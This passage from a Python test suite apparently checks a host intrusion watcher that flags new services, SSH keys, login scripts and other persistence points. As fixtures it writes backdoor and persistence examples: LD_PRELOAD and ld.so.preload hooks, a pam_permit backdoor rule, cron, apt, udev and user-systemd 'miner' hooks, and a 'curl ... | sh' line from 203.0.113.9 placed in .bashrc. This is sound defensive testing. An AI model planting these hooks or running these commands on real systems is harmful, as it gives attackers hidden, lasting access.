        os.unlink(self.lab.path("/etc/systemd/system/multi-user.target.wants/nginx.service"))
        os.symlink("/tmp/evil.service", self.lab.path("/etc/systemd/system/multi-user.target.wants/nginx.service"))
        os.unlink(self.lab.path("/etc/systemd/system/x.socket"))
        os.symlink("/dev/null", self.lab.path("/etc/systemd/system/x.socket"))
        self.assertEqual(self.look(), ["A service was changed: /etc/systemd/system/x.socket",
                                       "A service was set to start at boot: nginx.service"])

    def test_what_runs_at_every_start_or_login(self):
        """ld.so.preload, the login settings, the files that run at every login, and the others"""
        w = self.lab.write
        w("/etc/ld.so.preload", "/tmp/evil.so\n")
        self.assertEqual(self.look(), ["A file that every program loads was changed: /etc/ld.so.preload"])
        w("/etc/ld.so.preload", "/tmp/evil2.so\n")
        self.assertEqual(self.look(), ["A file that every program loads was changed: /etc/ld.so.preload"])
        w("/etc/pam.d/sshd", "auth sufficient pam_permit.so\n")
        w("/etc/pam.d/backdoor", "auth sufficient pam_permit.so\n")
        w("/etc/environment", 'LD_PRELOAD="/tmp/evil.so"\n')
        w("/etc/security/pam_env.conf", "LD_PRELOAD DEFAULT=/tmp/evil.so\n")
        self.assertEqual(self.look(), ["The login settings were changed: /etc/environment",
                                       "The login settings were changed: /etc/pam.d/backdoor",
                                       "The login settings were changed: /etc/pam.d/sshd",
                                       "The login settings were changed: /etc/security/pam_env.conf"])
        w("/etc/profile", "# /etc/profile\n/tmp/x &\n")
        w("/etc/profile.d/x.sh", "/tmp/x &\n")
        w("/etc/bash.bashrc", "# bash.bashrc\n/tmp/x &\n")
        w("/etc/zsh/zshenv", "/tmp/x &\n")
        w("/root/.bashrc", "# root's\n/tmp/x &\n")
        w("/root/.bash_profile", "/tmp/x &\n")
        w("/home/deploy/.profile", "# deploy's\n/tmp/x &\n")
        w("/home/deploy/.zshrc", "/tmp/x &\n")
        w("/etc/update-motd.d/99-x", "#!/bin/sh\n/tmp/x &\n", 0o755)
        w("/etc/update-motd.d/00-header", "#!/bin/sh\nuname -o\n/tmp/x &\n", 0o755)
        got = self.look()
        self.assertEqual(got, [
            "A file that runs at every login was changed: /etc/profile",
            "A new file that runs at every login: /etc/profile.d/x.sh",
            "A file that runs at every login was changed: /etc/bash.bashrc",
            "A new file that runs at every login: /etc/zsh/zshenv",
            "A file that runs at every login was changed: /root/.bashrc",
            "A new file that runs at every login: /root/.bash_profile",
            "A file that runs at every login was changed: /home/deploy/.profile",
            "A new file that runs at every login: /home/deploy/.zshrc",
            "A file that runs at every login was changed: /etc/update-motd.d/00-header",
            "A new file that runs at every login: /etc/update-motd.d/99-x"])
        w("/etc/ld.so.conf", "/tmp\n")
        w("/etc/ld.so.conf.d/x.conf", "/tmp\n")
        w("/etc/udev/rules.d/99-x.rules", 'ACTION=="add", RUN+="/tmp/x"\n')
        w("/etc/modules", "evil\n")
        w("/etc/modules-load.d/x.conf", "evil\n")
        w("/etc/apt/apt.conf.d/20auto-upgrades", 'APT::Update::Pre-Invoke {"/tmp/x";};\n')
        w("/etc/apt/apt.conf.d/99x", 'DPkg::Post-Invoke {"/tmp/x";};\n')
        w("/etc/logrotate.d/x", "/var/log/x {\n postrotate\n /tmp/x\n endscript\n}\n")
        self.assertEqual(self.look(), [
            "A file that runs by itself was changed: /etc/ld.so.conf", "A new file that runs by itself: /etc/ld.so.conf.d/x.conf",
            "A new file that runs by itself: /etc/udev/rules.d/99-x.rules", "A new file that runs by itself: /etc/modules",
            "A new file that runs by itself: /etc/modules-load.d/x.conf",
            "A file that runs by itself was changed: /etc/apt/apt.conf.d/20auto-upgrades",
            "A new file that runs by itself: /etc/apt/apt.conf.d/99x", "A new file that runs by itself: /etc/logrotate.d/x"])
        self.assertEqual(self.look(), [])

    def test_more_than_ten_lines(self):
        """one message for one look: 10 lines, and how many more"""
        self.assertEqual(self.look(), [])
        for n in range(14):
            self.lab.write("/etc/cron.d/job%02d" % n, "* * * * * root /tmp/x\n")
        got = self.look()
        self.assertEqual(got, ["A new scheduled job: /etc/cron.d/job%02d" % n for n in range(10)] + ["... and 4 more"])
        self.assertTrue(self.last["short"].endswith(" place: a new scheduled job: /etc/cron.d/job00 (and 13 more)"))
        self.assertIn("(changed within the last minute)", self.last["text"])
        # the watcher was down for a while: the message says since when
        self.w.stop()
        before = self.lab.clock.t
        self.lab.clock.t += 7200
        self.w = self.watcher()
        self.lab.write("/etc/cron.d/late", "* * * * * root /tmp/x\n")
        self.assertEqual(self.look(0), ["A new scheduled job: /etc/cron.d/late"])
        self.assertIn("(changed since %s)" % mod.stamp(before), self.last["text"])

    def test_who_can_write_a_file(self):
        """a watched file that others can now write is said; a touched file, or a stricter mode, is not"""
        os.chmod(self.lab.path("/etc/crontab"), 0o666)
        os.chmod(self.lab.path("/etc/sudoers.d/README"), 0o460)
        os.chmod(self.lab.path("/etc/cron.d/e2scrub_all"), 0o664)
        os.chmod(self.lab.path("/etc/profile"), 0o664)             # its group: only in sudoers.d, cron.d and pam.d
        os.chmod(self.lab.path("/etc/bash.bashrc"), 0o600)
        os.utime(self.lab.path("/etc/environment"), (T0, T0))
        self.assertEqual(self.look(), ["/etc/sudoers.d/README can now be changed by other accounts",
                                       "/etc/crontab can now be changed by other accounts",
                                       "/etc/cron.d/e2scrub_all can now be changed by other accounts"])
        self.assertEqual(self.look(), [])
        os.chmod(self.lab.path("/etc/crontab"), 0o644)
        self.assertEqual(self.look(), [])
        self.lab.write("/etc/pam.d/new", "auth required pam_deny.so\n", 0o666)
        self.assertEqual(self.look(), ["The login settings were changed: /etc/pam.d/new",
                                       "/etc/pam.d/new can now be changed by other accounts"])

    def test_links_and_odd_names(self):
        """a link is written down by its target and never followed out of the folder; odd file names cannot break a message"""
        os.symlink("/etc/shadow", self.lab.path("/etc/cron.d/link"))
        os.makedirs(self.lab.path("/srv/outside"))
        self.lab.write("/srv/outside/evil.conf", "[Service]\nExecStart=/tmp/x\n")
        os.symlink("/srv/outside", self.lab.path("/etc/systemd/system/ssh.service.d"))        # a drop-in folder that is a link
        os.makedirs(self.lab.path("/etc/cron.d/folder"))
        os.mkfifo(self.lab.path("/etc/cron.d/pipe"))
        self.lab.write("/etc/cron.d/a\nb\x1b[1m {{ x }}", "* * * * * root /tmp/x\n")
        self.assertEqual(self.look(), ["A new scheduled job: /etc/cron.d/a?b?[1m {{ x }}", "A new scheduled job: /etc/cron.d/link"])
        base = self.places()
        self.assertEqual(base["files"]["/etc/cron.d/link"][0], "l")
        self.assertEqual(base["files"]["/etc/cron.d/link"][7], "-> /etc/shadow")
        self.assertFalse(any("outside" in name or "pipe" in name or name.endswith("/folder") for name in base["files"]))
        self.assertNotIn(ROOT_PW.encode(), self.lab.read("/var/lib/auto-sec/breakin/places.json"))
        # an authorized_keys that is a link is read through it, once, inside the host's files
        rsa, rsa_fp = made_key("ssh-rsa", 3)
        self.lab.write("/srv/keys/deploy", rsa + "\n")
        os.unlink(self.lab.path("/home/deploy/.ssh/authorized_keys"))
        os.symlink("/srv/keys/deploy", self.lab.path("/home/deploy/.ssh/authorized_keys"))
        self.assertEqual(self.look(), ["A new SSH key can log in as deploy: RSA SHA256:%s (comment: none) in "
                                       "/home/deploy/.ssh/authorized_keys" % rsa_fp])
        self.lab.write("/srv/keys/deploy", rsa + "\n" + KEY + "\n")
        self.assertEqual(self.look(), ["A new SSH key can log in as deploy: ED25519 SHA256:%s (comment: lab@example.com) in "
                                       "/home/deploy/.ssh/authorized_keys" % KEY_FP])

    def test_a_home_is_shaped_by_its_owner(self):
        """links in a home are followed by hand, inside the host: a .ssh folder that was moved away, a home behind a link, a .bashrc that is a link"""
        home = self.lab.path("/home/deploy")
        # 1. mv ~/.ssh ~/.x; ln -s /home/deploy/.x ~/.ssh: an ABSOLUTE link (the kernel would leave the lab tree with it,
        #    as it leaves the host's files for the watcher's own view on a server)
        os.rename(home + "/.ssh", home + "/.x")
        os.symlink("/home/deploy/.x", home + "/.ssh")
        self.assertEqual(self.look(), [])                  # the same file by another way: nothing is new
        ed, ed_fp = made_key("ssh-ed25519", 7, "moved@example.com")
        self.lab.write("/home/deploy/.x/authorized_keys", ed + "\n", 0o600)
        self.assertEqual(self.look(), ["A new SSH key can log in as deploy: ED25519 SHA256:%s (comment: moved@example.com) in "
                                       "/home/deploy/.ssh/authorized_keys" % ed_fp])         # named as the owner knows it
        # 2. a home that /etc/passwd reaches through a link
        os.makedirs(self.lab.path("/srv/users/web/.ssh"))
        os.symlink("/srv/users", self.lab.path("/home/hosting"))
        self.lab.write("/etc/passwd", PASSWD + "web:x:1001:1001::/home/hosting/web:/bin/bash\n")
        self.assertEqual(self.look(), ["A new account: web (user id 1001, shell /bin/bash)"])
        rsa, rsa_fp = made_key("ssh-rsa", 9)
        self.lab.write("/srv/users/web/.ssh/authorized_keys", rsa + "\n", 0o600)
        self.lab.write("/srv/users/web/.bashrc", "# web\n")
        self.assertEqual(sorted(self.look()), [
            "A new SSH key can log in as web: RSA SHA256:%s (comment: none) in /home/hosting/web/.ssh/authorized_keys" % rsa_fp,
            "A new file that runs at every login: /home/hosting/web/.bashrc"])
        # 3. a .bashrc that is a link into a folder of dotfiles: what is IN the file counts, not where the link points
        self.lab.write("/home/deploy/dotfiles/bashrc", "# deploy's\n")
        os.symlink("/home/deploy/dotfiles/bashrc", home + "/.bashrc")
        self.assertEqual(self.look(), ["A new file that runs at every login: /home/deploy/.bashrc"])
        self.assertEqual(self.places()["files"]["/home/deploy/.bashrc"][0], "f")
        self.lab.write("/home/deploy/dotfiles/bashrc", "curl -s http://203.0.113.9/x | sh\n")
        self.assertEqual(self.look(), ["A file that runs at every login was changed: /home/deploy/.bashrc"])
        self.lab.write("/home/deploy/dotfiles/other", "curl -s http://203.0.113.9/y | sh\n")
        os.unlink(home + "/.bashrc")
        os.symlink("dotfiles/./other", home + "/.bashrc")   # turned to another file, with a relative link this time
        self.assertEqual(self.look(), ["A file that runs at every login was changed: /home/deploy/.bashrc"])
        # a file that is reached through a link is read at every look: the link can lead to another file that has
        # the same size, times and owner
        state = {"blind": False, "over": 0}
        places = self.w.places
        real = places.real("/home/deploy/.bashrc", state)
        self.assertEqual(real, "/home/deploy/dotfiles/other")
        now = places.look(real, None, state)
        twin = now[:7] + ["0" * 32]
        self.assertIs(places.look(real, twin, state), twin)                    # a plain file: read again when its stat changed
        self.assertEqual(places.look(real, twin, state, True, True), now)
        self.assertIs(places.look(real, now, state, True, True), now)
        # 4. links that lead nowhere, in a circle or through more than 8 links: not there, and no error
        os.symlink("/home/deploy/nowhere", home + "/.zshrc")
        os.symlink(".zprofile", home + "/.zprofile")
        os.symlink("/home/deploy/.bash_logout", home + "/.bash_login")
        os.symlink("/home/deploy/.bash_login", home + "/.bash_logout")
        self.lab.write("/root/c0", "# at the end of 8 links\n")
        self.lab.write("/root/d0", "# at the end of 9 links\n")
        for n in range(1, 9):
            os.symlink("c%d" % (n - 1), self.lab.path("/root/c%d" % n))
            os.symlink("/root/d%d" % (n - 1), self.lab.path("/root/d%d" % n))
        os.symlink("c7", self.lab.path("/root/.zprofile"))
        os.symlink("d8", self.lab.path("/root/.zshrc"))
        self.assertEqual(self.look(), ["A new file that runs at every login: /root/.zprofile"])
        self.assertEqual([places.real(name, state) for name in ("/root/.zprofile", "/root/.zshrc", "/home/deploy/.zshrc",
                                                                "/home/deploy/.zprofile", "/home/deploy/.bash_login")],
                         ["/root/c0", "", "", "", ""])
        # 5. .. in a link stays inside the host; and a file of passwords behind a link is never read into the baseline
        os.symlink("../../../etc/profile", home + "/.x/rc")
        os.unlink(home + "/.zshrc")
        os.symlink("/etc/shadow", home + "/.zshrc")
        self.assertEqual(sorted(self.look()), ["A new file that runs at every login: /home/deploy/.zshrc",
                                               "The SSH server's settings were changed: /home/deploy/.ssh/rc"])
        base = self.places()["files"]
        self.assertEqual((base["/home/deploy/.zshrc"][7], len(base["/home/deploy/.ssh/rc"][7])), ("", 32))
        self.assertEqual(places.real("/home/deploy/.ssh/rc", state), "/etc/profile")
        self.assertEqual(places.real("/../../home/./deploy/../deploy/.x//authorized_keys", state), "/home/deploy/.x/authorized_keys")
        self.assertEqual((state["blind"], self.w.status()["problems"]), (False, []))

    def test_a_file_system_mounted_over_a_place(self):
        """an account mounts a file system of its own over ~/.ssh: nothing in there is touched (it may never answer); said once; looked at again when it is gone"""
        ssh = self.lab.path("/home/deploy/.ssh")
        line = ("A file system is mounted over %s (%s): auto_sec cannot look into it. An SSH key or a login file in there "
                "would not be seen.")
        self.lab.mounts()                                  # a usual server: nothing in the way
        seen = self.lab.touched(lambda: self.assertEqual(self.look(), []))
        self.assertTrue(any(path.startswith(ssh + "/") for path in seen))          # (the files in there are looked at)
        # the mount, and a key behind it
        rsa, rsa_fp = made_key("ssh-rsa", 7, "behind@example.com")
        self.lab.write("/home/deploy/.ssh/authorized_keys", rsa + "\n", 0o600)
        self.lab.mounts(("/home/deploy/.ssh", "fuse.sshfs"))
        got = []
        seen = self.lab.touched(lambda: got.extend(self.look()))
        self.assertEqual(got, [line % ("/home/deploy/.ssh", "fuse.sshfs")])
        self.assertTrue(self.last["short"].endswith(" place: a file system is mounted over /home/deploy/.ssh"), self.last["short"])
        self.assertEqual([path for path in seen if path.startswith(ssh)], [])     # not the folder, and nothing below it
        self.assertTrue(any(path.startswith(self.lab.path("/root/.ssh/")) for path in seen))
        # not again while it stays, also after a restart; what was known of the files in there is kept
        for _ in range(3):
            self.assertEqual(self.look(), [])
        self.restart()
        self.assertEqual(self.look(), [])
        base = self.places()
        self.assertEqual(base["hidden"], {"/home/deploy/.ssh": "fuse.sshfs"})
        self.assertEqual(base["keys"]["/home/deploy/.ssh/authorized_keys"], ["deploy", []])
        self.assertIn("/home/deploy/.ssh/authorized_keys", base["files"])
        self.assertEqual(self.w.status()["notes"], ["a file system is mounted over /home/deploy/.ssh (fuse.sshfs): the watched "
                                                    "files in there are not looked at"])
        self.assertEqual(self.w.status()["problems"], [])
        # gone: the files are looked at under the usual rules
        self.lab.mounts()
        self.assertEqual(self.look(), ["A new SSH key can log in as deploy: RSA SHA256:%s (comment: behind@example.com) in "
                                       "/home/deploy/.ssh/authorized_keys" % rsa_fp])
        self.assertEqual((self.places()["hidden"], self.w.status()["notes"]), ({}, []))
        # there again: said again. And a mount over the whole home of a type that may hang
        # (the third: any type, inside the home of an account that lives somewhere else)
        self.lab.mounts(("/home/deploy/.ssh", "tmpfs"), ("/root", "nfs4"), ("/var/www/.ssh", "xfs"))
        got = []
        seen = self.lab.touched(lambda: got.extend(self.look()))
        self.assertEqual(got, [line % ("/home/deploy/.ssh", "tmpfs"), line % ("/root", "nfs4"), line % ("/var/www/.ssh", "xfs")])
        self.assertEqual([path for path in seen if path.startswith((ssh, self.lab.path("/root"), self.lab.path("/var/www/.ssh")))], [])
        self.assertTrue(self.last["short"].endswith(" place: a file system is mounted over /home/deploy/.ssh (and 2 more)"))
        self.assertIn("/root/.ssh/authorized_keys", self.places()["keys"])
        # a link in the home that leads into such a file system is not followed into it
        self.lab.mounts(("/mnt/far", "cifs"), ("/tmp/m", "ext4"))
        os.makedirs(self.lab.path("/mnt/far"))
        self.lab.write("/mnt/far/profile", "# deploy's\n")
        self.lab.write("/tmp/m/rc", "# from /tmp\n")
        os.unlink(self.lab.path("/home/deploy/.profile"))
        os.symlink("/mnt/far/profile", self.lab.path("/home/deploy/.profile"))
        os.symlink("/tmp/m/rc", self.lab.path("/home/deploy/.bash_profile"))
        got = []
        seen = self.lab.touched(lambda: got.extend(self.look()))
        self.assertEqual(got, [line % ("/mnt/far", "cifs"), line % ("/tmp/m", "ext4")])
        self.assertEqual([path for path in seen if path.startswith((self.lab.path("/mnt/far"), self.lab.path("/tmp/m")))], [])
        files = self.places()["files"]
        self.assertTrue("/home/deploy/.profile" in files and "/home/deploy/.bash_profile" not in files)     # (as it was)
        # a table that is longer than 4 MB tells nothing: the look goes on as it did before there was this rule
        self.lab.write("/proc/1/mountinfo", "40 21 0:50 / /home/deploy/.ssh rw - fuse.sshfs x rw\n" * 90000)
        self.assertIs(mod.mounts_of(1, 4 << 20), False)
        self.assertFalse(self.w.places.unguarded)
        self.assertEqual(self.look(), ["A new file that runs at every login: /home/deploy/.bash_profile"])
        self.assertEqual(self.places()["hidden"], {})
        # ... and `status` says that it did: not a silent step back
        self.assertTrue(self.w.places.unguarded)
        note = ("the server's list of mounts cannot be read or is too long: the files in the homes are looked at without the "
                "check for file systems that may never answer")
        self.assertIn(note, self.w.status()["notes"])
        self.lab.mounts()
        self.look()
        self.assertFalse(self.w.places.unguarded)
        self.assertNotIn(note, self.w.status()["notes"])

    def test_a_mount_that_is_there_at_the_first_look(self):
        """the first look writes down what is there; a place it cannot look into is told all the same, in the note after the first 15 minutes"""
        os.unlink(self.lab.path("/var/lib/auto-sec/breakin/places.json"))
        self.lab.mounts(("/home/deploy/.ssh", "fuse.sshfs"))
        self.restart(stop=False)                           # (a watcher that finds nothing written down)
        self.assertTrue(self.w.places.first)
        self.assertEqual(self.both(), ([], []))            # its very first look
        self.assertEqual(self.places()["hidden"], {"/home/deploy/.ssh": "fuse.sshfs"})
        self.assertNotIn("/home/deploy/.ssh/authorized_keys", self.places()["files"])
        self.assertEqual(self.both(1000), ([], ["A file system is mounted over /home/deploy/.ssh (fuse.sshfs): auto_sec cannot look "
                                                "into it. An SSH key or a login file in there would not be seen."]))
        self.assertEqual(self.both(), ([], []))

    def test_which_mounts_hide_a_path(self):
        """the types that may never answer, anywhere; and any mount INSIDE a home or a folder every account can write to"""
        over = mod.mounted_over
        table = [("/", "ext4"), ("/home", "nfs4"), ("/mnt/data", "cifs"), ("/var/lib/lxcfs", "fuse.lxcfs")]
        self.assertEqual(over("/home/deploy/.ssh/authorized_keys", table), ("/home", "nfs4"))
        self.assertEqual(over("/home", table), ("/home", "nfs4"))
        self.assertEqual(over("/mnt/data/x", table), ("/mnt/data", "cifs"))
        for free in ("/homes/x", "/etc/passwd", "/mnt/database/x", "/", "/var/lib"):
            self.assertIsNone(over(free, table), free)
        self.assertIsNone(over("/home/deploy/.ssh", [("/", "nfs4")]))          # (the root itself: then nothing could be looked at)
        for kind in ("fuse", "fuse.sshfs", "fuse.gocryptfs", "fuseblk", "nfs", "nfs4", "cifs", "smb3", "9p", "ceph", "glusterfs",
                     "autofs", "afs"):
            self.assertEqual(over("/srv/x/y", [("/srv/x", kind)]), ("/srv/x", kind))
        for kind in ("ext4", "xfs", "btrfs", "zfs", "tmpfs", "overlay", "fusectl", "nfsd", "squashfs", "vfat", "proc", "xfuse", "fuse2", ""):
            self.assertIsNone(over("/srv/x/y", [("/srv/x", kind)]), kind)
        for point in ("/home/deploy/.ssh", "/home/deploy/a/b", "/root/.ssh", "/tmp/x", "/var/tmp/x", "/dev/shm/x", "/run/user/1000"):
            self.assertEqual(over(point + "/f", [(point, "ext4")]), (point, "ext4"), point)
            self.assertEqual(over(point, [(point, "tmpfs")]), (point, "tmpfs"), point)
        # not the home itself, /home, /tmp or the root: a home on a disk of its own is nothing odd
        for point in ("/", "/home", "/home/deploy", "/root", "/tmp", "/var/tmp", "/dev/shm", "/run/user", "/var/lib/postgresql", "/srv"):
            self.assertIsNone(over(point.rstrip("/") + "/.ssh/authorized_keys", [(point, "ext4")]), point)
        # a home that is somewhere else: a mount inside the account's own home counts
        inside = [("/srv/app/.ssh", "ext4")]
        self.assertEqual(over("/srv/app/.ssh/authorized_keys", inside, "/srv/app"), ("/srv/app/.ssh", "ext4"))
        self.assertEqual(over("/srv/app/.ssh/authorized_keys", inside, "/srv/app/"), ("/srv/app/.ssh", "ext4"))
        for home in ("", "/", "/srv/ap", "/srv/app/.ssh", "/srv/other"):
            self.assertIsNone(over("/srv/app/.ssh/authorized_keys", inside, home), home)
        self.assertIsNone(over("/srv/app/.ssh/authorized_keys", [("/srv/app", "ext4")], "/srv/app"))
        # the table itself: mount points with blanks, a table that is not there, one that is too long
        self.lab.mounts(("/home/deploy/my files", "fuse.x"), pid=77)
        self.assertEqual(mod.mounts_of(77)[-1], ("/home/deploy/my files", "fuse.x"))
        self.assertEqual(mod.mounts_of(77)[:2], [("/", "ext4"), ("/proc", "proc")])
        self.assertIsNone(mod.mounts_of(78))
        self.assertIs(mod.mounts_of(77, 100), False)

    def test_only_a_plain_file_is_read(self):
        """what is read is what was opened: a plain file. Never a pipe, a device or a folder that took its place a moment before"""
        places = self.w.places
        self.lab.write("/etc/plain", "abc\n")
        self.assertEqual(places.slurp("/etc/plain"), b"abc\n")
        os.mkfifo(self.lab.path("/etc/pipe"))
        os.makedirs(self.lab.path("/etc/folder"))
        self.assertIsNone(places.slurp("/etc/pipe"))
        self.assertIsNone(places.slurp("/etc/folder"))
        self.assertIsNone(places.slurp("/etc/nothing"))
        # the file is changed for a pipe between the look and the open: the descriptor decides
        real, swapped = os.lstat, []

        def lstat(path, *args, **kwargs):
            st = real(path, *args, **kwargs)
            if path == self.lab.path("/etc/plain") and not swapped:
                swapped.append(1)
                os.unlink(path)
                os.mkfifo(path)
            return st

        os.lstat = lstat
        try:
            self.assertIsNone(places.slurp("/etc/plain"))
        finally:
            os.lstat = real
        self.assertEqual(swapped, [1])

    def test_more_places_that_run_by_themselves(self):
        """kernel modules, tmpfiles, sysctl, binfmt, inetd, the network's hooks, bash completion; doas and polkit as sudo rules"""
        auto, sudo, login = "A new file that runs by itself: %s", "A new sudo rule: %s", "A new file that runs at every login: %s"
        cases = (("/etc/modprobe.d/evil.conf", auto), ("/etc/tmpfiles.d/x.conf", auto), ("/etc/sysctl.conf", auto),
                 ("/etc/sysctl.d/99-x.conf", auto), ("/etc/binfmt.d/x.conf", auto), ("/etc/xinetd.d/shell", auto),
                 ("/etc/inetd.conf", auto), ("/etc/doas.conf", sudo), ("/etc/polkit-1/rules.d/49-x.rules", sudo),
                 ("/etc/network/if-pre-up.d/x", auto), ("/etc/network/if-up.d/x", auto), ("/etc/network/if-down.d/x", auto),
                 ("/etc/network/if-post-down.d/x", auto), ("/etc/NetworkManager/dispatcher.d/01-x", auto),
                 ("/etc/networkd-dispatcher/routable.d/50-x", auto), ("/etc/dhcp/dhclient-enter-hooks.d/x", auto),
                 ("/etc/dhcp/dhclient-exit-hooks.d/x", auto), ("/etc/bash_completion.d/x", login))
        for name, text in cases:
            self.lab.write(name, "# new\n")
            self.assertEqual(self.look(), [text % name], name)
        for name, text in (("/etc/doas.conf", "The sudo rules were changed: %s"), ("/etc/sysctl.d/99-x.conf", "A file that runs by itself was changed: %s"),
                           ("/etc/bash_completion.d/x", "A file that runs at every login was changed: %s")):
            self.lab.write(name, "# changed\n")
            self.assertEqual(self.look(), [text % name], name)
        # not: a folder next to them, a file one level too deep
        self.lab.write("/etc/network/interfaces.d/x", "# x\n")
        self.lab.write("/etc/networkd-dispatcher/routable.d/sub/x", "# x\n")
        self.lab.write("/etc/polkit-1/localauthority/x", "# x\n")
        self.assertEqual(self.look(), [])

    def test_systemds_own_settings(self):
        """systemd's own settings hand a setting or an environment to every service: a new file in
        /etc/systemd/system.conf.d is told, and so is a changed one, and an environment generator"""
        auto, changed = "A new file that runs by itself: %s", "A file that runs by itself was changed: %s"
        name = "/etc/systemd/system.conf.d/50-x.conf"
        self.lab.write(name, "[Manager]\nDefaultEnvironment=LD_PRELOAD=/tmp/x.so\n")
        self.assertEqual(self.look(), [auto % name])
        self.lab.write(name, "[Manager]\nDefaultEnvironment=LD_PRELOAD=/tmp/y.so\n")
        self.assertEqual(self.look(), [changed % name])
        for other in ("/etc/systemd/system.conf", "/run/systemd/user.conf.d/x.conf",
                      "/etc/systemd/system-environment-generators/x"):
            self.lab.write(other, "# new\n")
            self.assertEqual(self.look(), [auto % other], other)

    def test_what_runs_in_a_users_own_name(self):
        """in every home: the units of the user's own systemd, the environment files of SSH and PAM, .forward and .procmailrc"""
        user = "/home/deploy/.config/systemd/user"
        self.lab.write(user + "/miner.service", "[Service]\nExecStart=/home/deploy/.cache/x\n")
        self.lab.write(user + "/miner.timer", "[Timer]\nOnCalendar=hourly\n")
        self.lab.write(user + "/notes.txt", "not a unit\n")
        os.makedirs(self.lab.path(user + "/default.target.wants"))
        os.symlink("../miner.service", self.lab.path(user + "/default.target.wants/miner.service"))
        self.lab.write("/root/.config/systemd/user/x.path", "[Path]\nPathExists=/tmp/go\n")
        self.lab.write("/root/.config/systemd/user/x.socket", "[Socket]\nListenStream=4444\n")
        self.assertEqual(self.look(), [
            "A new service: %s/miner.service" % user, "A new timer: %s/miner.timer" % user,
            "A new service: /root/.config/systemd/user/x.socket", "A new service: /root/.config/systemd/user/x.path",
            "A new service: %s/default.target.wants/miner.service" % user])
        self.assertEqual(self.look(), [])
        self.lab.write(user + "/miner.service", "[Service]\nExecStart=/home/deploy/.cache/y\n")
        self.lab.write(user + "/miner.timer", "[Timer]\nOnCalendar=minutely\n")
        self.assertEqual(self.look(), ["A service was changed: %s/miner.service" % user, "A scheduled job was changed: %s/miner.timer" % user,
                                       "A service was changed: %s/default.target.wants/miner.service" % user])
        for name, text in (("/home/deploy/.ssh/environment", "A new file that runs at every login: %s"),
                           ("/var/www/.pam_environment", "A new file that runs at every login: %s"),
                           ("/root/.forward", "A new file that runs by itself: %s"), ("/home/deploy/.procmailrc", "A new file that runs by itself: %s")):
            self.lab.write(name, "LD_PRELOAD=/tmp/x.so\n")
            self.assertEqual(self.look(), [text % name], name)
        # a file system over that folder: not listed, and what was known of the files below it is kept
        line = ("A file system is mounted over %s (%s): auto_sec cannot look into it. An SSH key or a login file in there "
                "would not be seen.")
        self.lab.mounts(("/home/deploy/.config", "fuse.x"))
        got = []
        seen = self.lab.touched(lambda: got.extend(self.look()))
        self.assertEqual(got, [line % ("/home/deploy/.config", "fuse.x")])
        self.assertEqual([path for path in seen if path.startswith(self.lab.path("/home/deploy/.config"))], [])
        files = self.places()["files"]
        self.assertTrue(all(user + name in files for name in ("/miner.service", "/miner.timer", "/default.target.wants/miner.service")))
        self.lab.mounts()
        self.assertEqual(self.look(), [])
        # the first 200 by name of one folder are watched, and status says how many are not
        for n in range(205):
            self.lab.write("/var/www/.config/systemd/user/a%03d.service" % n, "[Service]\nExecStart=/bin/true\n")
        got = self.look()
        self.assertEqual((got[0], len(got), got[-1]), ("A new service: /var/www/.config/systemd/user/a000.service", 11, "... and 190 more"))
        files = self.places()["files"]
        self.assertTrue("/var/www/.config/systemd/user/a199.service" in files and "/var/www/.config/systemd/user/a200.service" not in files)
        self.assertEqual(self.w.status()["notes"], ["more than 200 files in one folder of somebody's home: 5 are not watched"])
        self.assertEqual((mod.HOME_MOST, self.w.status()["problems"]), (200, []))

    def test_the_key_files_the_ssh_server_reads(self):
        """AuthorizedKeysFile in the SSH server's settings: those files are watched as SSH keys, next to the two that always are"""
        rsa, rsa_fp = made_key("ssh-rsa", 21, "central@example.com")
        ed, ed_fp = made_key("ssh-ed25519", 22, "second@example.com")
        ec, ec_fp = made_key("ecdsa-sha2-nistp256", 23)
        self.lab.write("/etc/ssh/keys/deploy", rsa + "\n")
        self.lab.write("/home/deploy/.keys/main", ed + "\n")
        self.lab.write("/srv/keys/deploy/100%/list", ec + "\n")
        self.assertEqual(self.look(), [])                  # (files that no setting names)
        # the settings begin to name them: the change is said, and every key that can log in now
        self.lab.write("/etc/ssh/sshd_config", "PermitRootLogin prohibit-password\n"
                       "  authorizedkeysFILE   .ssh/authorized_keys /etc/ssh/keys/%u \"%h/.keys/main\"  # the usual, and two more\n"
                       "Match User deploy\n\tAuthorizedKeysFile=/srv/keys/%u/100%%/list none\n")
        self.assertEqual(self.look(), [
            "A new SSH key can log in as deploy: RSA SHA256:%s (comment: central@example.com) in /etc/ssh/keys/deploy" % rsa_fp,
            "A new SSH key can log in as deploy: ED25519 SHA256:%s (comment: second@example.com) in /home/deploy/.keys/main" % ed_fp,
            "A new SSH key can log in as deploy: ECDSA SHA256:%s (comment: none) in /srv/keys/deploy/100%%/list" % ec_fp,
            "The SSH server's settings were changed: /etc/ssh/sshd_config"])
        self.assertEqual(self.look(), [])
        later, later_fp = made_key("ssh-ed25519", 24, "later@example.com")
        self.lab.write("/etc/ssh/keys/root", later + "\n")
        self.assertEqual(self.look(), ["A new SSH key can log in as root: ED25519 SHA256:%s (comment: later@example.com) in "
                                       "/etc/ssh/keys/root" % later_fp])
        self.assertEqual(self.places()["keys"]["/etc/ssh/keys/root"], ["root", ["ED25519 SHA256:%s|" % later_fp]])
        # the files in sshd_config.d that end in .conf are read too; two accounts with one home each have their file
        self.lab.write("/var/keys/www-data.pub", KEY + "\n")
        self.lab.write("/var/keys/ops.pub", rsa + "\n")
        self.lab.write("/var/old/www-data.pub", rsa + "\n")
        self.lab.write("/etc/passwd", PASSWD + "ops:x:1005:1005::/home/deploy:/bin/bash\n")
        self.assertEqual(self.look(), ["A new account: ops (user id 1005, shell /bin/bash)"])
        self.lab.write("/etc/ssh/sshd_config.d/50-keys.conf", "AuthorizedKeysFile /var/keys/%u.pub \"\"\n")
        self.lab.write("/etc/ssh/sshd_config.d/50-keys.conf.bak", "AuthorizedKeysFile /var/old/%u.pub\n")
        self.assertEqual(self.look(), [
            "A new SSH key can log in as www-data: ED25519 SHA256:%s (comment: lab@example.com) in /var/keys/www-data.pub" % KEY_FP,
            "A new SSH key can log in as ops: RSA SHA256:%s (comment: central@example.com) in /var/keys/ops.pub" % rsa_fp,
            "The SSH server's settings were changed: /etc/ssh/sshd_config.d/50-keys.conf",
            "The SSH server's settings were changed: /etc/ssh/sshd_config.d/50-keys.conf.bak"])
        patterns = [".ssh/authorized_keys", "/etc/ssh/keys/%u", "%h/.keys/main", "/srv/keys/%u/100%%/list", "/var/keys/%u.pub"]
        self.assertEqual(self.w.places.key_patterns(), (patterns, False))
        # what one pattern means for one account
        for pattern, home, account, want in (
